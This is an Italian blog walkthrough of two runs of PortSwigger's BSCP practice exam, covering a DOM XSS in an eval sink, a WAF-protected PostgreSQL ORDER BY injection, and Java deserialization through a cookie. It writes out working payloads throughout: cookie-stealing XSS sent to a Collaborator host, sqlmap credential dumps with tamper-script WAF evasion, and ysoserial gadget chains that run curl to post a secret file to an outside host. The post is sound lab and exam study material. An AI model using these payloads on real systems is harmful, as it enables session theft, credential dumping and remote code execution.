---
layout: post
title: "Due volte la stessa catena: dove il copia-incolla si è rotto"
date: 2026-12-04
categories: [web-security, walkthrough]
tags: [portswigger, bscp, practice-exam, burp-suite, dom-xss, sql-injection, deserialization, ysoserial, waf-bypass, identification]
excerpt: "Ho fatto il practice exam BSCP di PortSwigger due volte, e tutte e due erano gli stessi tre bug nello stesso ordine — una DOM XSS dentro un sink eval, una SQL injection PostgreSQL in ORDER BY, una Java deserialization su un cookie. Poi la seconda run ha bloccato ogni scorciatoia della prima: il filtro della XSS vietava le parentesi, quindi non potevo chiamare una funzione; la SQLi stava dietro un WAF; e il cookie di deserialization, identico byte per byte, ha rifiutato il mio gadget. L'identificazione era gratis. L'exploitation è mutata ogni singola volta."
description: "Due run del practice exam BSCP, la stessa catena a tre stadi entrambe le volte, e una seconda run che ha rotto ogni copia-incolla della prima: XSS senza parentesi, un WAF sulla SQLi, e un gadget di deserialization che cambia versione di libreria."
lang: it
page_id: twice-through-the-same-chain
permalink: /posts/twice-through-the-same-chain/
---

Avevo la password dell'administrator in mano, ero loggato, e avevo appena ritrovato lo stesso cookie `admin-prefs` che avevo bucato sessanta minuti prima — byte per byte lo stesso oggetto serializzato. Così ho incollato l'esatto payload ysoserial che aveva letto `/home/carlos/secret` sulla prima app, l'ho inviato, e ho ricevuto un `500` e nient'altro. Nessun hit su Collaborator. Stesso cookie, stesso gadget, stesso comando, stesso me, un'ora dopo. La prima run del practice exam mi ha insegnato la catena. La seconda ha passato due ore a insegnarmi che conoscere la catena e conoscere l'*exploit* sono due cose diverse — e il divario tra le due è esattamente dove vive l'esame.

## Setup

Il practice exam BSCP di PortSwigger è due web app e un cronometro da quattro ore, la stessa forma a tre stadi dell'esame vero: **Stage 1 foothold**, **Stage 2 privilege escalation**, **Stage 3 data exfiltration**. L'ho fatto due volte. In entrambe le run, le app si sono rivelate le stesse tre classi di vulnerabilità nello stesso ordine:

1. una **DOM XSS** che finisce in un sink `eval`, per il foothold;
2. una **SQL injection PostgreSQL in `ORDER BY`**, per la privesc;
3. una **Java deserialization** su un cookie, per l'exfil.

E tutte e due le volte ho chiuso con un'ora di margine. Suona come comodità finché non noti che quell'ora è esattamente ciò che i cambi di scenario si sarebbero mangiati se avessi continuato a trattare la seconda run come la prima. L'identificazione si è ripetuta e mi è costata quasi nulla. L'exploitation è cambiata a ogni stadio, e ogni cambiamento era una piccola lezione sul perché "stessa vuln" non è "stesso attacco".

## Scoreboard

| Stage | Classe di vuln | Run 1 — come si è sfruttata | Run 2 — il cambio che ha rotto il copia-incolla |
|---|---|---|---|
| 1 | DOM XSS → sink `eval` | Il filtro bloccava solo le keyword di *exfil*; una call `window['alert'](...)` passava, quindi ho nascosto lo stealer in `eval(atob(…))` | Il filtro bloccava le **parentesi** — nessuna chiamata di funzione; l'esecuzione doveva passare da un'**assegnazione** (`location=…`), che ha imposto un breakout diverso |
| 2 | SQLi PostgreSQL in `ORDER BY` | sqlmap confermava al primo colpo, dump error-based | Un **WAF** rispondeva a ogni probe con `403`; servivano `--random-agent` + `--tamper` per passare |
| 3 | Java deserialization (cookie) | `ysoserial CommonsCollections6` → RCE → exfil | **Cookie identico byte per byte**, ma CC6 non scattava; il gadget era passato a **Commons Collections 4.0**, trovato con una sonda URLDNS |

Tre stadi, tre travestimenti della stessa verità: il tell che nominava il bug era riutilizzabile; il payload non lo era mai.

## Stage 1 — La XSS che non mi lasciava chiamare una funzione

Entrambe le app avevano il sink identico. Una search box recupera i risultati via XHR e fa questo con la risposta:

```javascript
eval('var searchResultsObj = ' + this.responseText);
```

Il server riflette il tuo search term, senza escape, dentro il JSON che viene `eval`-uato:

```json
{"results":[],"searchTerm":"IL_TUO_INPUT_QUI"}
```

Quindi non è XSS in HTML — un `<img onerror>` finisce dentro una stringa JS e lì resta, inerte. È **JavaScript injection**: rompi la stringa e il tuo input *è* codice. **Stage 1, interattivo** — il payload deve scattare nel browser della vittima, consegnato dall'exploit server.

**La Run 1** aveva una deny-list lato server — "Potentially dangerous search term" — ma blanda. Una call in bracket notation passava liscia:

```
"-window['alert'](window['document']['cookie'])-"
```

Bloccava solo l'*esfiltrazione*: `fetch`, `Image`, il letterale `document.cookie`. La soluzione era smettere di dare al filtro keyword leggibili e seppellire tutto lo stealer in base64:

```
"-window['eval'](window['atob']('<base64 di: new Image().src=...+document.cookie>'))-"
```

In chiaro restano solo `window`, `eval`, `atob`; il filtro vede base64 opaco; il cookie arriva su Collaborator. Sessione di carlos, rubata.

**La Run 2** sembrava un copia-incolla e non lo era. Primo: il filtro era più severo — la *stessa* call `alert` in bracket che funzionava un'ora prima ora era rifiutata di netto. Anche il trucco base64 `eval(atob(…))` era rifiutato. L'ho isolato con probe a singolo token (`"-window-"`, `"-eval-"`, `"-atob-"` passavano tutti; `"-alert(1)-"` no) e la risposta era brutale: **le parentesi erano bloccate.** Niente `(`, niente `)`. Non puoi chiamare una funzione senza di esse — e questo uccide `alert`, `fetch`, `Image`, `atob`, `String.fromCharCode`, tutto.

Cosa resta quando non puoi chiamare niente? L'**assegnazione**. Non chiami una funzione, imposti una proprietà per il suo effetto collaterale:

```javascript
location='//COLLAB/'+document.cookie
```

Nessuna parentesi, da nessuna parte. `location=` innesca una navigazione; il cookie viaggia nell'URL; lo leggi dall'access log dell'exploit server o da Collaborator. Ma la prima versione di questo tirava un errore di sintassi in console, e l'errore è tutta la lezione:

```
Uncaught SyntaxError: Invalid left-hand side in assignment
```

Avevo riusato la forma di breakout della Run 1, `"-…-"`, che impacchetta il payload come operando:

```javascript
{"searchTerm":""-location='//COLLAB/'+document.cookie-""}
```

Qui `""-location` viene letto come una *sottrazione*, e poi `=` prova ad assegnare a `("" - location)` — che non è un left-hand side valido. Il wrapper `"-…-"` funziona per un'**espressione o una chiamata** (`"" - alert(…) - ""` è una sottrazione legittima di un valore di ritorno), ma un'**assegnazione** non può essere un operando. La soluzione è smettere di impacchettare e rendere l'assegnazione uno statement a sé:

```
"};location='//COLLAB/'+document.cookie;//
```

Che chiude pulito:

```javascript
var searchResultsObj = {"results":[],"searchTerm":""};location='//COLLAB/'+document.cookie;//"}
```

`"}` chiude la stringa e l'oggetto; `;` apre un nuovo statement; `//` commenta il `"}` finale che il server ha appeso. È la regola di breakout a cui non avevo dato un nome fino a questa run:

| Cosa inietti | Forma del breakout |
|---|---|
| Un'espressione o una **chiamata** (`alert(…)`, `fetch(…)`) | `"-…-"` — il tuo codice è un operando |
| Un'**assegnazione** o più statement (`location=…`) | `"};…;//` — chiudi, esegui uno statement, commenta il resto |

HTTP e JS che falliscono su layer diversi, di nuovo: il *filtro* (HTTP/server) ha deciso che non potevo usare le parentesi, e il *parser* (JS/client) ha deciso che la mia assegnazione non poteva essere un operando. Due muri indipendenti, ognuno con la sua risposta.

## Stage 2 — La stessa injection, ora dietro un WAF

Entrambe le app avevano una injection PostgreSQL nel parametro di ordinamento di una ricerca avanzata — un contesto `ORDER BY`, e questo conta: non puoi fare `UNION` dentro un `ORDER BY`, quindi è territorio boolean/error/time-based, non il dump pulito da union. La scansione passiva di Burp l'ha flaggata entrambe le volte appendendo un apice (`order=ASC'`).

**La Run 1** era la versione pulita. Punti sqlmap sul parametro, lo lasci lavorare:

```bash
sqlmap -u 'https://LAB-ID.web-security-academy.net/advanced_search?...&organize_by=DATE&...' \
  -p organize_by --batch --dbms=postgresql --level=5 --risk=3 --technique=BEST \
  --cookie='session=...; _lab=...'
```

Ha confermato injection boolean, error e stacked-query al primo passaggio. L'error-based è quella che vuoi per il dump — veloce, niente attese da cinque secondi a carattere:

```bash
sqlmap ... -p organize_by --technique=E -D public -T users -C username,password --dump
```

Credenziali in chiaro (questi lab non hashano), login come `administrator`, fatto.

**La Run 2** ha lanciato lo stesso comando e ha ricevuto `[CRITICAL] all tested parameters do not appear to be injectable` — insieme a **`403 (Forbidden) - 1239 times`**. Un WAF. L'injection era reale (l'apice di Burp la rompeva ancora); il WAF stava solo scartando i payload di sqlmap a vista, a partire dal suo User-Agent. Due interruttori hanno fatto passare:

```bash
sqlmap -u 'https://LAB-ID.web-security-academy.net/filtered_search?...&order=ASC&...' \
  -p order --batch --dbms=postgresql --level=5 --risk=3 \
  --random-agent --tamper=space2comment,between,charencode \
  --cookie='session=...; _lab=...'
```

`--random-agent` elimina l'header "sono sqlmap"; gli script tamper riscrivono i payload così la firma non combacia — `space2comment` uccide gli spazi su cui il WAF si fissa, `between` riscrive gli operatori di confronto, `charencode` URL-encoda il resto. Ha confermato subito, PostgreSQL, error-based di nuovo disponibile. Tieni gli stessi flag di evasione anche sul dump, o torni dritto a sbattere sul muro dei `403`.

I `500` che l'error-based genera sembrano allarmanti nel log e qui sono del tutto normali: la tecnica `CASE`/`CAST` *estrae i dati attraverso errori SQL controllati*. Lo status code è il canale di exfil, non un fallimento.

## Stage 3 — Il cookie identico che ha rifiutato il mio gadget

Entrambe le app portavano un cookie chiamato `admin-prefs`, e il primo sguardo è tutta l'identificazione:

```
admin-prefs=H4sIAAAAAAAA%2f...
```

`%2f` significa URL-encoded; togli quello e inizia con `H4sI`, che è la base64 dei magic byte di gzip (`1f 8b 08`). Quindi la pipeline è URL-decode → base64 → gunzip, e ciò che ne esce inizia con `ac ed 00 05`:

```
¬í sr lab.actions.common.serializable.AdminPrefs ...
```

`0xACED` è il magic dello stream di serializzazione Java. Il server sta chiamando `readObject()` su un valore che controllo io — **insecure Java deserialization**, **Stage 3, non interattivo** (lo innesco con la mia richiesta, nessuna vittima necessaria). Il riflesso che trova tutto questo è semplice e vale la pena allenarlo: *ogni cookie che è base64 e/o gzip di qualcosa va decodificato, sempre.* I magic byte nominano il linguaggio a vista:

| Primi byte / prefisso | Runtime |
|---|---|
| `AC ED 00 05` · base64 `rO0AB` · gzip+b64 `H4sI…` | **Java** |
| `O:8:"…"` · base64 di `a:2:{…}` | **PHP** |
| `80 04` / `80 05` · base64 `gAS…` | **Python pickle** |
| `AAEAAAD/////` | **.NET** |

Nella Run 2 il cookie era *byte per byte* lo stesso oggetto `AdminPrefs` della Run 1. Ho dato per scontato che anche l'exploit fosse identico. Non lo era.

**La Run 1** è stata un lavoro ysoserial diretto, una volta superato il fatto che ysoserial è nato per Java 8 e il mio box gira su JDK 25 (il module system blocca la reflection che gli serve; `CommonsCollections6` evita il gadget `TemplatesImpl`/xalan e vuole solo una manciata di `--add-opens`):

```bash
INNER='curl -s -d @/home/carlos/secret https://COLLAB/exfil'
B64=$(printf %s "$INNER" | base64 -w0)
java --add-opens=java.base/java.lang=ALL-UNNAMED \
     --add-opens=java.base/java.util=ALL-UNNAMED \
     --add-opens=java.base/java.lang.reflect=ALL-UNNAMED \
  -jar ysoserial.jar CommonsCollections6 "bash -c {echo,$B64}|{base64,-d}|bash" \
  | gzip | base64 -w0 | python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read()))'
```

`Runtime.exec` non è una shell — niente pipe, niente redirect, gli spazi spezzano gli argomenti — quindi il comando viene contrabbandato con il trucco delle graffe: `bash -c {echo,BASE64}|{base64,-d}|bash` non ha spazi dentro il token che `bash -c` riceve, e `bash` riespande le graffe in una pipeline vera. Metti l'output in `admin-prefs`, invialo a `/admin`, polli Collaborator, il secret è nel body della POST.

**La Run 2**: stesso comando, stesso CC6, `500`, silenzio. Ed è qui che per poco bruciavo l'ora di margine — un `500` *sembra* esecuzione (la deserializzazione tira un'eccezione dopo aver lanciato il gadget, come nella Run 1). Non prova nulla. Il gadget può essere assente dal classpath e la deserializzazione fallire senza mai eseguire il mio comando. Dovevo separare "la deserializzazione funziona" da "questo gadget scatta", e la sonda per farlo è **URLDNS**:

```bash
java --add-opens=java.base/java.net=ALL-UNNAMED \
  -jar ysoserial.jar URLDNS http://COLLAB \
  | gzip | base64 -w0 | python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read()))'
```

URLDNS usa solo classi del JDK — nessuna libreria esterna — e fa una singola lookup DNS quando viene deserializzato. La lookup è arrivata su Collaborator. Questo ha risposto a due domande in una: la deserializzazione raggiunge il sink, e il box riesce a uscire in rete. Quindi il problema era puramente il **gadget RCE**, e il motivo sono le versioni di libreria:

| Gadget ysoserial | Richiede Apache Commons Collections |
|---|---|
| `CommonsCollections5` · `6` · `7` | **3.1** |
| `CommonsCollections2` · `4` | **4.0** |

La Run 1 aveva Commons Collections 3.1 (CC6 scattava). La Run 2, a quanto pare, no. Invece di indovinare, ho generato un payload per ogni gadget candidato, ognuno con un `nslookup <label>.COLLAB` dove la label nomina il gadget (`cc2`, `cc3`, `cc4`, `beanutils1`, …), li ho lanciati tutti, e ho guardato quale label tornava in DNS. È arrivato `cc4`: **CommonsCollections4**, Commons Collections 4.0. Cambi il gadget, tieni il comando col trucco delle graffe, leggi il secret.

Il `500` non significava niente. La label DNS significava tutto. Gli status code mentono su questo bug; l'hit out-of-band è l'unica verità.

## Il pattern

Tre stadi, e a ognuno la stessa divisione: **l'identificazione era economica e si ripeteva; l'exploitation era specifica e mutava.** Il sink `eval` si annunciava allo stesso modo entrambe le volte. L'apice sull'`ORDER BY` rompeva allo stesso modo entrambe le volte. Il cookie `H4sI…` → `0xACED` decodificava alla stessa classe entrambe le volte. Se l'esame valutasse l'identificazione, la seconda run sarebbe stata quindici minuti.

Ma valuta l'exploitation, e la seconda app ha cambiato esattamente la cosa che avevo smesso di guardare. Il filtro della XSS è passato da "blocca le parole di exfil" a "blocca le parentesi", e quell'unica differenza mi ha spostato dal *chiamare* una funzione all'*assegnare* una proprietà — un breakout diverso, un tutto diverso. La SQLi si è fatta crescere un WAF, e l'injection che avevo già dimostrato era inutile finché `--tamper` non ha rimodellato il payload. La deserialization aveva letteralmente gli stessi byte, e il gadget è cambiato comunque di versione di libreria sotto di esso.

Il filo onesto è che **la mia prima mossa nella seconda run era sbagliata a ogni stadio, e sempre per lo stesso motivo**: tiravo fuori il payload della prima run invece di rileggere cosa *questa* app stesse davvero rifiutando. L'errore del filtro, il conteggio dei `403`, il `500` muto — ognuno mi diceva con precisione cosa era cambiato, e ogni volta la soluzione partiva nel momento in cui leggevo il segnale invece di rimandare la scorciatoia.

## Esame e campo

**Il tell di identificazione e l'exploit sono due skill diverse — mettili a budget separati.** Riconoscere un cookie serializzato Java (`H4sI…`/`rO0…`/`AC ED`) è un riflesso da trenta secondi. Ottenere RCE attraverso di esso è una caccia al gadget che dipende dalle librerie esatte del server. Non lasciare che un'identificazione veloce ti faccia aspettare un exploit veloce.

**Quando un payload smette di funzionare tra due app della stessa classe, isola cosa è cambiato con probe a singolo token.** Il filtro senza-parentesi è caduto fuori da `"-window-"` (passa) contro `"-alert(1)-"` (fallisce) in quattro richieste. Indovinare sarebbe costato molto di più.

**Conosci i tuoi contesti di breakout.** Un'injection dentro una stringa JS che viene `eval`-uata si rompe in modo diverso per una chiamata (`"-expr-"`) e per un'assegnazione o più statement (`"};stmt;//"`). `Invalid left-hand side in assignment` è il parser che ti dice che il tuo statement è stato impacchettato come operando — cambia il breakout, non il payload.

**Un WAF trasforma un'injection confermata in `403`, non in "non iniettabile".** Quando sqlmap dice che un parametro non è iniettabile *e* il log è pieno di `403`, è lavoro di evasione, non un bug morto: prima `--random-agent`, poi gli script `--tamper` adatti a ciò su cui il WAF si fissa.

**Sulla deserialization cieca, lo status code è rumore — usa URLDNS per spezzare la diagnosi.** Un `500` non prova nulla. URLDNS (solo JDK, nessuna libreria) risponde a "la deserializzazione raggiunge il sink e il box riesce a uscire?" in un colpo solo; solo dopo cicli i gadget RCE, e metti una label a ciascuno così l'hit out-of-band nomina il vincitore.

**Commons Collections viene in due versioni di libreria e ysoserial si divide su quelle.** CC5/6/7 vogliono la 3.1; CC2/4 vogliono la 4.0. Due app della stessa famiglia d'esame possono montare versioni diverse, quindi un gadget che funzionava un'ora fa non è scontato.

## Cosa viene dopo

Il practice exam mi ha dato la catena due volte, e la lezione non è la catena — è che la varietà dell'esame vive un livello sotto la classe di vuln, nel filtro esatto, nella regola WAF esatta, nella versione di libreria esatta. Quindi le prossime sessioni smettono di allenare l'*identificazione* (quel riflesso c'è) e iniziano ad allenare il *pivot*: nel momento in cui un payload noto rimbalza, quanto velocemente leggo il segnale specifico — il messaggio del filtro, il conteggio dei `403`, il `500` muto — e rimodello l'exploit invece di rimandarlo? Voglio che "il copia-incolla è appena fallito" inneschi in automatico uno sweep di isolamento a singolo token, come già fa il decodificare un cookie strano. Quando il pivot è un riflesso e non uno stallo da due minuti, prenoto l'esame vero.

## Takeaway

- Identificazione ed exploitation sono budget separati: un sink `eval`, un apice su `ORDER BY` e un cookie `H4sI…`/`0xACED` si nominano da soli all'istante, ma il payload che batte ciascuno è specifico al filtro, al WAF e alle librerie di quell'app.
- Il contesto di breakout decide la forma: inietta una **chiamata** in una stringa `eval`-uata con `"-expr-"`, ma un'**assegnazione** (`location=…`, l'unica esecuzione rimasta quando le parentesi sono filtrate) con `"};stmt;//"` — `Invalid left-hand side in assignment` significa che hai impacchettato uno statement come operando.
- Una SQLi confermata che risponde con `403 × N` è un WAF, non un non-bug: `--random-agent` per togliere lo User-Agent di sqlmap, poi `--tamper=space2comment,between,charencode` per rimodellare il payload oltre la firma.
- Su una Java deserialization cieca un `500` non prova nulla — lancia **URLDNS** (solo JDK) per confermare che il sink è raggiunto e che il box può uscire, *poi* cicla i gadget RCE, mettendo una label a ciascuno (`nslookup cc2.COLLAB`, `cc4.…`) così l'hit DNS nomina quello che scatta.
- I gadget Commons Collections di ysoserial si dividono per versione di libreria — CC5/6/7 vogliono la 3.1, CC2/4 la 4.0 — quindi un cookie identico byte per byte può comunque richiedere un gadget diverso su un'app diversa.

## Riferimenti utili

- [PortSwigger Web Security Academy: DOM-based vulnerabilities](https://portswigger.net/web-security/dom-based) · [SQL injection](https://portswigger.net/web-security/sql-injection) · [Insecure deserialization](https://portswigger.net/web-security/deserialization) · [Exploiting Java deserialization with ysoserial](https://portswigger.net/web-security/deserialization/exploiting)
- [frohoff/ysoserial](https://github.com/frohoff/ysoserial) · [sqlmap tamper scripts](https://github.com/sqlmapproject/sqlmap/tree/master/tamper)
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [Le mie note per l'esame BSCP](https://github.com/matteo-brandolino/bscp-exam-notes)

*Tutte le tecniche mostrate sono state eseguite in un ambiente di laboratorio isolato (Web Security Academy di PortSwigger). Attaccare sistemi che non possiedi o per cui non hai un'autorizzazione scritta è illegale nella maggior parte delle giurisdizioni.*
